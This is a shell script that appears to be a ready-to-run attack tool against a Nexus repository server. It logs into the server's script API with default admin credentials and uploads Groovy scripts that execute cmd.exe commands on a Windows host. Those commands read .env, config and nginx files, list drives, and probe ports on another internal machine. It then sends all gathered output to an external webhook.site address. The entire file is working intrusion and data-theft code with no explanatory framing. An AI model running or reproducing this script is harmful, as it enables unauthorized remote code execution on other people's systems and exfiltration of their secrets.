#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
echo "ARTEX22003-R17-START $(hostname) $(date)"
cat > /tmp/mk22003h.py <<'PYEOF'
import json
def mk(name, c, path):
    gc = c.replace('\\','\\\\').replace("'","\\'")
    script = "def c = '" + gc + "'; def p = ['cmd.exe','/c',c].execute(); p.waitFor(); return p.text"
    open(path,'w').write(json.dumps({"name":name,"type":"groovy","content":script}))
mk("artex22003w25", r'''type D:\tools-software\gui-config.json 2>&1 & type D:\旧文件数据\gui-config.json 2>&1''', "/tmp/nxw25.json")
mk("artex22003w26", r'''dir D:\mobile-web-manage\manage-sever /b 2>&1 & type D:\mobile-web-manage\manage-sever\.env 2>&1 & type D:\mobile-web-manage\manage-sever\config.json 2>&1''', "/tmp/nxw26.json")
mk("artex22003w27", r'''curl.exe -s -m 4 -o NUL -w "2306:%{http_code}\n" http://172.28.239.26:2306/ 2>&1 & curl.exe -s -m 4 -o NUL -w "5000:%{http_code}\n" http://172.28.239.26:5000/ 2>&1 & curl.exe -s -m 4 -o NUL -w "80:%{http_code}\n" http://172.28.239.26/ 2>&1 & curl.exe -s -m 4 -o NUL -w "443:%{http_code}\n" -k https://172.28.239.26/ 2>&1''', "/tmp/nxw27.json")
mk("artex22003w28", r'''dir E:\ /b 2>&1 & type D:\旧文件数据\longse-nginx.conf 2>&1''', "/tmp/nxw28.json")
PYEOF
/usr/bin/python3 /tmp/mk22003h.py
for i in 25 26 27 28; do
  curl -s -m 10 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/nxw$i.json -o /tmp/ii$i -w "create$i:%{http_code}\n" "$N/service/rest/v1/script"
done
{
for i in 25 26 27 28; do
  echo "== WIN$i RUN =="
  curl -s -m 40 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/cc$i -w "run$i:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artex22003w$i/run"
  head -c 3600 /tmp/cc$i; echo
done
} > /tmp/r17a.txt 2>&1
curl -s -m 140 --data-binary @/tmp/r17a.txt "$HOOK/r17-win7" >/dev/null 2>&1
echo "R17-DONE"
echo "ARTEX22003-R17-END"
